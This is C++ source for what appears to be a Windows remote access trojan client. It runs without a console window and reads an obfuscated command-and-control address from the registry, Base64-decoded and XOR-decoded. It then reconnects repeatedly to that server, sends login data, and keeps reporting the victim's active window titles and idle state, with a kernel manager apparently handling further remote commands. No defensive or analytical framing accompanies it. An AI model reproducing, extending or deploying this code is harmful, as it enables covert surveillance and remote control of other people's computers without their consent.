
#include "pch.h"
#include "KernelManager.h"
#include "login.h"
#pragma comment(linker,"/subsystem:\"windows\" /entry:\"mainCRTStartup\"")

static CONNECT_INFO g_connent = {8000, "127.0.0.1"};


BYTE IsBusycomputer(UINT nmin = 1)
{
	LASTINPUTINFO lpi;
	lpi.cbSize = sizeof(lpi);
	GetLastInputInfo(&lpi);
	if ((::GetTickCount() - lpi.dwTime) > 1000 * 60 * nmin)
	{
		return TOKEN_IDLE_PC;
	}
	return TOKEN_BUSY_PC;
}

BYTE PreviousIdl = TOKEN_IDLE_PC ;  
HWND PreviousHwnd = NULL;			

void StartLine(CONNECT_INFO* pConnect)
{
	
	CClientSocket clientSocket;

	while (1)
	{

		ULONGLONG dwTickCount = GetTickCount64();

		if (pConnect->nPort == 0 || CPublic::g_bServiceExit) break;

		if (!clientSocket.Connect(pConnect->szHost, pConnect->nPort))
		{
			
			Sleep(60000);
			continue;
		}

		DWORD upTickCount = GetTickCount64() - dwTickCount;
		
		CKernelManager manager(&clientSocket, pConnect->szHost, pConnect->nPort);
		
		
		if (!SendLoginInfo(&clientSocket, upTickCount))
		{
			clientSocket.Disconnect();
			Sleep(60000);
			continue;
		}
		
		
		int Second = 0;
		
		do
		{	
			
			if (WaitForSingleObject(clientSocket.m_hEvent, 3000) == WAIT_OBJECT_0)
			{
				Sleep(60000);
				break;
			}

			
			if (CPublic::g_bServiceExit)
				break;

			
			HWND m_hFocus = GetForegroundWindow();
			if (m_hFocus != PreviousHwnd)
			{
				PreviousHwnd = m_hFocus;
				BYTE m_title[MAX_PATH +1] = {0};
				GetWindowTextA(m_hFocus,(LPSTR)&m_title[1],MAX_PATH);
				if (lstrlenA((LPSTR)&m_title[1]) == 0)
					lstrcatA((LPSTR)&m_title[1],"无");
				m_title[0] = TOKEN_ACTIVE_WINDOWS;
				clientSocket.Send(m_title, sizeof(m_title));
			}

			
			if (Second == 4)
			{
				
				BYTE bToken = IsBusycomputer(5);
				if (PreviousIdl != bToken)
				{
					PreviousIdl = bToken;
					clientSocket.Send(&bToken, 1);
				}
				Second = 0;
			}
			Second++;

		} while (1);

	}

}


BOOL GetConnect(CONNECT_INFO* info)
{
	char * pDecode = GetREGInfo("Mov");


	if(strlen(pDecode) > 1 )
	{
		PBYTE data = new BYTE[1024];
		int nLen = Base64decode((char*)data,pDecode);
		if (nLen == sizeof(CONNECT_INFO))
		{
			char* p = (char*)data;
			for (int i = 0;i<sizeof(CONNECT_INFO);i++)
			{
				p[i]^= 'F';
			}

			RtlCopyMemory(info,data,sizeof(CONNECT_INFO));
			delete[] data;
			return TRUE;
		}
	}

	return FALSE;
}


int main()
{
	CONNECT_INFO m_connent = {0};


	if (!GetConnect(&m_connent))
		RtlCopyMemory(&m_connent,&g_connent,sizeof(CONNECT_INFO));
	do{

		CPublic::g_Mov = false;
		CPublic::g_bServiceExit = false;

		
		HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)StartLine, &m_connent, 0, NULL);
		WaitForSingleObject(hThread, INFINITE);
		CloseHandle(hThread);

		if (!GetConnect(&m_connent))   
			break;

	}while(CPublic::g_Mov);   
}

